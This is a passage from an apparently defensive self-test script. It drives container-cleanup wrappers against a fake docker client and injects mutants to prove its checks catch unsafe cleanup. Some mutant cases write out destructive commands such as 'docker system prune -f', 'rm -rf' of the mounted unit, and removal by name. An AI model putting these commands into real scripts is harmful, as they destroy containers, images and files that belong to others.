    # (never an ok, never a FAIL: a mutant that timed out must not read as caught), except where GOKILL=1 says the run is meant to be killed.
    : >"$log"; : >"$FAKE_IMGS"; rm -f "$created" "$pidf"; rm -rf "$tmpd"; mkdir -p "$tmpd"
    env TMPDIR="$tmpd" FAKE_PIDFILE="$pidf" "$@" ${extra[@]+"${extra[@]}"} PATH="$fb:$PATH" FAKE_DOCKER_LOG="$log" FAKE_CREATED="$created" \
      timeout "${GO_TMO:-30}" bash "$unit/gates/$label.sh" true >/dev/null 2>&1; rc=$?
    if [ "$rc" = 124 ] && [ "${GOKILL:-0}" != 1 ]; then echo "SELFTEST BUG: $label: the wrapper hit the ${GO_TMO:-30} s wall budget (rc 124): this case did not run to its point"; fi
  }
  sigrun() { # <signal> <watchdog s> <env...> [stdin from $work/in]: start the wrapper, wait until the fake created its container, signal ONLY the wrapper; sets rc
    local s="$1" wd="$2" wp wdp; shift 2
    : >"$log"; : >"$sig"; rm -f "$created" "$pidf"; rm -rf "$tmpd"; mkdir -p "$tmpd"
    # python3 starts it with SIGINT at its default (a background job of a non-interactive shell would inherit SIG_IGN, which no trap can undo)
    python3 -I -c 'import os, signal, sys; signal.signal(signal.SIGINT, signal.SIG_DFL); os.execvp(sys.argv[1], sys.argv[1:])' \
      env TMPDIR="$tmpd" FAKE_PIDFILE="$pidf" FAKE_SIGLOG="$sig" FAKE_SLEEP=30 "$@" ${extra[@]+"${extra[@]}"} IN_RUBY_TIMEOUT=60 PATH="$fb:$PATH" FAKE_DOCKER_LOG="$log" FAKE_CREATED="$created" \
      bash "$unit/gates/$label.sh" true >/dev/null 2>&1 </dev/null &
    wp=$!
    for _ in $(seq 1 50); do [ -s "$created" ] && break; sleep 0.1; done
    ( sleep "$wd"; kill -9 "$wp" 2>/dev/null ) >/dev/null 2>&1 &
    wdp=$!
    kill -s "${s%%+*}" "$wp"
    if [[ $s == *+* ]]; then sleep 0.5; kill -s "${s#*+}" "$wp"; fi   # "TERM+INT": a second signal while the first is being handled
    wait "$wp"; rc=$?
    kill "$wdp" 2>/dev/null; wait "$wdp" 2>/dev/null
    [ ! -s "$pidf" ] || kill -9 "$(cat "$pidf")" 2>/dev/null
    return 0
  }
  buildsig() { # a signal during the build: start the wrapper with a slow build, wait until the build has begun, TERM only the wrapper; sets rc
    local wp wdp
    : >"$log"; : >"$FAKE_IMGS"; rm -f "$created" "$pidf"; rm -rf "$tmpd"; mkdir -p "$tmpd"
    python3 -I -c 'import os, signal, sys; signal.signal(signal.SIGINT, signal.SIG_DFL); os.execvp(sys.argv[1], sys.argv[1:])' \
      env TMPDIR="$tmpd" FAKE_PIDFILE="$pidf" FAKE_BUILD_SLEEP=30 FAKE_SLEEP=0 ${extra[@]+"${extra[@]}"} PATH="$fb:$PATH" FAKE_DOCKER_LOG="$log" FAKE_CREATED="$created" \
      bash "$unit/gates/$label.sh" true >/dev/null 2>&1 </dev/null &
    wp=$!
    for _ in $(seq 1 50); do [ -s "$FAKE_IMGS" ] && break; sleep 0.1; done
    ( sleep 4; kill -9 "$wp" 2>/dev/null ) >/dev/null 2>&1 &
    wdp=$!
    kill -s TERM "$wp"; wait "$wp"; rc=$?
    kill "$wdp" 2>/dev/null; wait "$wdp" 2>/dev/null
    return 0
  }
  local name=""; case "$label" in in-ruby) name=IN_RUBY_NAME=someone-elses ;; esac
  if want a; then # (a) a name conflict (no container was created): nothing is removed
    go FAKE_CONFLICT=1 $name; if grep -q '^rm ' "$log"; then echo "FAIL $label: a name conflict removed something: $(grep '^rm ' "$log" | head -1)"; else echo "ok $label: a name conflict removes nothing"; fi
  fi
  if want b; then # (b) a timeout after the create: the container THIS run created is removed by its id, never by name
    case "$label" in
      in-ruby) sigrun TERM 15 FAKE_SLEEP=30 $name ;; # same exit trap as the wrapper's own timeout kill, but sent once the fake created its container (no 1 s clock race)
      *) sigrun TERM 15 FAKE_SLEEP=30 $name ;; # a TERM once the fake created its container: deterministic, no clock race
    esac
    if [ -s "$created" ] && [ "$(grep '^rm ' "$log")" = "rm -f $(cat "$created")" ]; then echo "ok $label: a timeout removes the created container by its id"; else echo "FAIL $label: a timed-out run did not remove exactly its own id: $(grep '^rm ' "$log" | head -2 | tr '\n' '|')"; fi
  fi
  if want c; then # (c) a normal exit: only the created id is ever removed, and the exit code is the run's own
    go FAKE_RC=7 $name
    o="$(grep '^rm ' "$log" | grep -Ev "$id64" || true)"; if [ -z "$o" ]; then echo "ok $label: a normal exit removes nothing by name"; else echo "FAIL $label: a normal exit removed by name or a non-id: $(head -1 <<<"$o")"; fi
    case "$label" in image | live) ;; *) if [ "$rc" = 7 ]; then echo "ok $label: the exit trap keeps the run's exit code"; else echo "FAIL $label: the exit code was $rc, not the run's 7"; fi ;; esac
    if [ -z "$(find "$tmpd" -mindepth 1 -print -quit)" ]; then echo "ok $label: nothing of its own is left in TMPDIR"; else echo "FAIL $label: left $(find "$tmpd" -mindepth 1 | head -1) in TMPDIR"; fi
  fi
  if want d; then # (d) a container that writes a foreign id into every mounted path: that id is never removed
    go FAKE_SLEEP=0 FAKE_FOREIGN="$foreign" $name; o="$(grep '^rm ' "$log" || true)"; if [[ "$o" == *"$foreign"* ]]; then echo "FAIL $label: removed a foreign id a container wrote into a mounted path"; else echo "ok $label: a foreign id written into a mounted path is never removed"; fi
  fi
  if want e; then # (e) a garbage or two-line cidfile removes nothing
    go FAKE_SLEEP=0 FAKE_CIDCONTENT=garbage $name; if grep -q '^rm ' "$log"; then echo "FAIL $label: removed something on a garbage cidfile"; else echo "ok $label: a garbage cidfile removes nothing"; fi
    go FAKE_SLEEP=0 FAKE_CIDCONTENT=two $name; if grep -q '^rm ' "$log"; then echo "FAIL $label: removed something on a two-line cidfile"; else echo "ok $label: a two-line cidfile removes nothing"; fi
  fi
  if want g; then
    case "$label" in
      in-dotnet | in-php | in-ruby) # (g) a TMPDIR inside the mounted unit would make the cidfile writable from the container: refused before any run
        mkdir -p "$unit/scratch-tmp"; go FAKE_SLEEP=0 TMPDIR="$unit/scratch-tmp" $name
        if [ "$rc" = 2 ] && ! grep -q '^run ' "$log"; then echo "ok $label: a TMPDIR inside the mounted unit is refused (rc 2, no run)"; else echo "FAIL $label: ran with the cidfile directory inside the mounted unit (rc $rc)"; fi
        rm -rf "$unit/scratch-tmp" ;;
    esac
  fi
  if want img; then
    case "$label" in
      image | live) # the image removed is the one THIS run built, under a tag no other run shares; none when the build failed
        local t1 t2 i1
        go FAKE_SLEEP=0; t1="$(sed -n 's/^build .* -t \([^ ]*\) .*/\1/p' "$log" | head -1)"; o="$(grep '^rmi ' "$log")"; read -r _ i1 <"$FAKE_IMGS"
        go FAKE_SLEEP=0; t2="$(sed -n 's/^build .* -t \([^ ]*\) .*/\1/p' "$log" | head -1)"; 
        if [ -n "$t1" ] && [ -n "$i1" ] && [ "$o" = "rmi $i1" ] && [ "$t1" != "$t2" ]; then echo "ok $label: removes only the image it built (by its id, never by tag), under a tag unique to the run"; else echo "FAIL $label: tag '$t1' vs '$t2', image '$i1', removal '$o'"; fi
        go FAKE_SLEEP=0 FAKE_BUILDFAIL=1; if grep -q '^rmi ' "$log"; then echo "FAIL $label: removed an image after its own build failed"; else echo "ok $label: no image is removed when the build failed"; fi ;;
    esac
  fi
  if want build; then
    case "$label" in
      image | live | in-php) # (k) a signal DURING the build: the partial image this run began is removed by its label, nothing by name or tag, no container touched
        local i1; buildsig; read -r _ i1 <"$FAKE_IMGS"
        if [ "$rc" = 143 ] && [ -n "$i1" ] && [ "$(grep '^rmi ' "$log")" = "rmi $i1" ] && ! grep -q '^rm ' "$log"; then echo "ok $label: a signal during the build removes the partial image by its label (143), not by name or tag"; else echo "FAIL $label: interrupted build: rc $rc (want 143), image '$i1', removals '$(grep -E '^rmi? ' "$log" | head -2 | tr '\n' '|')'"; fi ;;
    esac
    case "$label" in
      in-php) # a FINISHED build of the cached dev image stays (it is the cache)
        go FAKE_SLEEP=0; if [ "$rc" = 0 ] && grep -q '^build ' "$log" && ! grep -q '^rmi ' "$log"; then echo "ok $label: a finished build of the cache image is kept"; else echo "FAIL $label: the cache image was removed or the run failed (rc $rc)"; fi ;;
    esac
  fi
  if want guard; then
    case "$label" in
      image | live) # an image that already has the run's tag is refused: never re-tagged, never removed
        go FAKE_SLEEP=0 FAKE_TAG_EXISTS=1
        if [ "$rc" != 0 ] && ! grep -q '^build ' "$log" && ! grep -q '^rmi ' "$log"; then echo "ok $label: a pre-existing image with the run's tag is refused (no build, no rmi)"; else echo "FAIL $label: built over or removed a pre-existing tag (rc $rc): $(grep -E '^(build|rmi) ' "$log" | head -1 | cut -c1-60)"; fi ;;
    esac
  fi
  if want sig; then # (h) TERM to the wrapper reaches the docker client promptly, the wrapper exits 143, the created container is removed by id; INT exits 130
    sigrun TERM 4 $name
    if [ "$rc" = 143 ] && grep -q '^TERM$' "$sig" && [ -s "$created" ] && [ "$(grep '^rm ' "$log")" = "rm -f $(cat "$created")" ]; then echo "ok $label: TERM is forwarded to the client at once, exit 143, the container is removed by id"; else echo "FAIL $label: TERM: rc $rc (want 143), client saw '$(tr '\n' ' ' <"$sig")', removals '$(grep '^rm ' "$log" | head -2 | tr '\n' '|')'"; fi
    sigrun INT 4 $name
    if [ "$rc" = 130 ] && grep -Eq '^(INT|TERM)$' "$sig" && [ "$(grep '^rm ' "$log")" = "rm -f $(cat "$created")" ]; then echo "ok $label: INT reaches the client, exit 130, the container is removed by id"; else echo "FAIL $label: INT: rc $rc (want 130), client saw '$(tr '\n' ' ' <"$sig")', removals '$(grep '^rm ' "$log" | head -2 | tr '\n' '|')'"; fi
  fi
  if want second; then # (l) a SECOND signal while the first is handled ends it at once, with the first signal's code (143 after TERM, 130 after INT)
    local s2 w2
    for s2 in TERM+TERM INT+INT; do
      w2=143; [[ $s2 == INT* ]] && w2=130
      sigrun "$s2" 4 FAKE_IGNORE_TERM=1 $name
      if [ "$rc" = "$w2" ] && [ "$(grep '^rm ' "$log")" = "rm -f $(cat "$created")" ]; then echo "ok $label: a second signal ($s2) ends it at once with the first signal's code $w2, the container removed by id"; else echo "FAIL $label: $s2: rc $rc (want $w2), removals '$(grep '^rm ' "$log" | head -2 | tr '\n' '|')'"; fi
    done
  fi
  if want ign; then # (i) a container that ignores TERM does not hang the wrapper: it gives up after its grace and removes the container by id
    sigrun TERM 20 FAKE_IGNORE_TERM=1 $name
    if [ "$rc" = 143 ] && [ "$(grep '^rm ' "$log")" = "rm -f $(cat "$created")" ]; then echo "ok $label: a client that ignores TERM is bounded (exit 143, then removed by id)"; else echo "FAIL $label: ignoring TERM: rc $rc (want 143), removals '$(grep '^rm ' "$log" | head -2 | tr '\n' '|')'"; fi
  fi
  if want stdin; then
    case "$label" in
      in-dotnet | in-php | in-ruby) # (j) the caller's stdin reaches the docker client (a background job would otherwise get /dev/null)
        : >"$log"; rm -f "$created" "$pidf" "$work/stdin"; rm -rf "$tmpd"; mkdir -p "$tmpd"
        printf 'hello-stdin' | env TMPDIR="$tmpd" FAKE_PIDFILE="$pidf" FAKE_STDIN="$work/stdin" FAKE_SLEEP=0 ${extra[@]+"${extra[@]}"} PATH="$fb:$PATH" FAKE_DOCKER_LOG="$log" FAKE_CREATED="$created" bash "$unit/gates/$label.sh" true >/dev/null 2>&1
        if [ "$(cat "$work/stdin" 2>/dev/null)" = hello-stdin ]; then echo "ok $label: the caller's stdin reaches the docker client"; else echo "FAIL $label: stdin did not reach the docker client"; fi ;;
    esac
  fi
}
'''

def cc_cases():
    import tempfile
    if ONLY and ONLY != "container-cleanup":
        pass
    elif not ONLY and shutil.which("timeout"):
        base = tempfile.mkdtemp(prefix="cc-")
        hf = os.path.join(base, "harness.sh")
        with open(hf, "w", encoding="utf-8") as fh:
            fh.write(CC_HARNESS)
        muts = {'name': ('docker rm -f "$id"', 'docker rm -f "by-name"', 'b e'), 'valid': ('[[ $id =~ ^[0-9a-f]{64}$ ]]', 'true', 'b e'), 'trap': ('trap cleanup EXIT', ':', 'b e'), 'nocid': ('--cidfile "$cidd/cid" ', '', 'b e'), 'nofwd': ('kill -s TERM "$child" 2>/dev/null || true', ':', 'sig'), 'fg': ('  "$@" <&0 &\n  child=$!\n  local r=0\n  wait "$child" || r=$?', '  local r=0\n  "$@" <&0 || r=$?', 'sig'), 'mask': ('rm -rf "$cidd"', 'rm -rf "$cidd"; exit 0 #', 'c'), 'nostdin': ('"$@" <&0 &', '"$@" &', 'stdin'), 'nosecond': ('trap "exit $1" TERM INT', 'trap ":" TERM INT', 'second')}
        jobs = {}
        def job(jid, mutation=None, groups=""):
            d = os.path.join(base, jid)
            os.makedirs(d + "/w")
            shutil.copytree(os.path.join(M, "template"), d + "/unit", ignore=shutil.ignore_patterns("bin", "obj", ".cache"))
            if mutation:
                rel, old, new = mutation
                s = open(os.path.join(d, "unit", rel), encoding="utf-8").read()
                if old not in s:
                    return None
                open(os.path.join(d, "unit", rel), "w", encoding="utf-8").write(s.replace(old, new, 1))
            return subprocess.Popen(["bash", "-c", '. "$1"; cleanup_cases "$2/w" "$2/unit" in-dotnet "$3"', "cc", hf, d, groups],
                                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        jobs["real"] = job("real")
        for k, (old, new, groups) in muts.items():
            jobs[k] = job(k, ("gates/in-dotnet.sh", old, new), groups)
        res = {k: (p.communicate()[0] if p else None) for k, p in jobs.items()}
        shutil.rmtree(base, ignore_errors=True)
        o = res["real"]
        say("FAIL" not in o and o.count("\nok ") + o.startswith("ok ") >= 13, "in-dotnet: removes only the container it created (conflict, timeout, normal exit, foreign id in a mounted path, garbage and two-line cidfiles, TMPDIR inside the unit; %d behaviours)" % o.count("\nok ") if o else "no output")
        desc = {'name': 'a trap that removes by name', 'valid': 'no 64-hex check on the cidfile', 'trap': 'no exit trap', 'nocid': 'no --cidfile on the run', 'nofwd': 'a signal that is not forwarded to the client', 'fg': 'the client back in the foreground', 'mask': 'a trap that masks the exit code', 'nostdin': "a background client without the caller's stdin", 'nosecond': 'no immediate exit on a second signal'}
        for k in muts:
            r = res[k]
            if r is None:
                say(False, "in-dotnet: %s: mutant did not apply" % k)
            else:
                say("\nFAIL" in "\n" + r, "in-dotnet: %s -> RED (behaviour)" % desc[k])
                if "\nFAIL" in "\n" + r: print("MUTATION-RED: in-dotnet " + desc[k])
    wrel = T + "gates/in-dotnet.sh"
    case("container-cleanup", "in-dotnet.sh: a cidfile under the mounted unit", wrel, '--cidfile "$cidd/cid"', '--cidfile "$unit/cid"', "not the private")
    case("container-cleanup", "in-dotnet.sh: a run without --cidfile", wrel, '--cidfile "$cidd/cid" ', '', "has no --cidfile")
    case("container-cleanup", "in-dotnet.sh: a removal by name", wrel, 'docker rm -f "$id"', 'docker rm -f "by-name"', "only `docker rm -f")
    case("container-cleanup", "in-dotnet.sh: no 64-hex validation", wrel, '[[ $id =~ ^[0-9a-f]{64}$ ]]', 'true', "not validated")
    case("container-cleanup", "in-dotnet.sh: no exit trap", wrel, 'trap cleanup EXIT', ':', "no trap on EXIT")
    case("container-cleanup", "in-dotnet.sh: rm -rf of something that is not its own mktemp path", wrel, 'rm -rf "$cidd"', 'rm -rf "$unit"', "own mktemp path")
    case("container-cleanup", "in-dotnet.sh: a `podman rm` by name", wrel, 'docker rm -f "$id"', 'podman rm -f "by-name"', "only `docker rm -f")
    case("container-cleanup", "in-dotnet.sh: a `docker system prune`", wrel, 'rm -rf "$cidd"', 'docker system prune -f; rm -rf "$cidd"', "prune")
    case("container-cleanup", "in-dotnet.sh: `docker container run` without --cidfile", wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(docker container run --rm --init ', "has no --cidfile")
    case("container-cleanup", "in-dotnet.sh: a line continuation between docker and run without --cidfile", wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(docker \\\n  run --rm --init ', "has no --cidfile")
    case("container-cleanup", "in-dotnet.sh: `podman run` without --cidfile", wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(podman run --rm --init ', "has no --cidfile")
    case("container-cleanup", "in-dotnet.sh: a variable-held binary (\"$DOCKER\" run) without --cidfile", wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=("$DOCKER" run --rm --init ', "has no --cidfile")
    case("container-cleanup", 'in-dotnet.sh: docker compose run without --cidfile', wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(docker compose run --init ', "has no --cidfile")
    case("container-cleanup", 'in-dotnet.sh: docker-compose run without --cidfile', wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(docker-compose run --init ', "has no --cidfile")
    case("container-cleanup", 'in-dotnet.sh: docker create (the start comes after) without --cidfile', wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(docker create --init ', "has no --cidfile")
    case("container-cleanup", 'in-dotnet.sh: nerdctl run without --cidfile', wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(nerdctl run --init ', "has no --cidfile")
    case("container-cleanup", 'in-dotnet.sh: nerdctl container run without --cidfile', wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(nerdctl container run --init ', "has no --cidfile")
    case("container-cleanup", "in-dotnet.sh: a compose run says it can never comply", wrel, 'cmd=(docker run --rm --init --cidfile "$cidd/cid" ', 'cmd=(docker compose run --init ', "can never comply")
cc_cases()

# ---- the header cannot drift ----------------------------------------------------------------------------------------------------------
if not ONLY:
    src = open(CHECK, encoding="utf-8").read()
    header = src.split("\nset -uo pipefail")[0]
    ids = re.findall(r'^@rule\("([a-z-]+)"\)', src, re.M)
    missing = [r for r in ids if not re.search(r"^#   %s\s" % re.escape(r), header, re.M)]
    say(not missing, "the check header lists every registered rule (%d rules)%s" % (len(ids), "" if not missing else " :: missing " + str(missing)))
    listed = re.findall(r"^#   ([a-z-]+)\s{2,}", header, re.M)
    say(set(listed) <= set(ids), "the check header lists no rule that is not registered%s" % ("" if set(listed) <= set(ids) else " :: " + str(sorted(set(listed) - set(ids)))))

print()
print("service-dotnet-selftest: %s (%d ok, %d failed)" % ("ok" if failed == 0 else "FAIL", passed, failed))
sys.exit(1 if failed else 0)
PYSELF
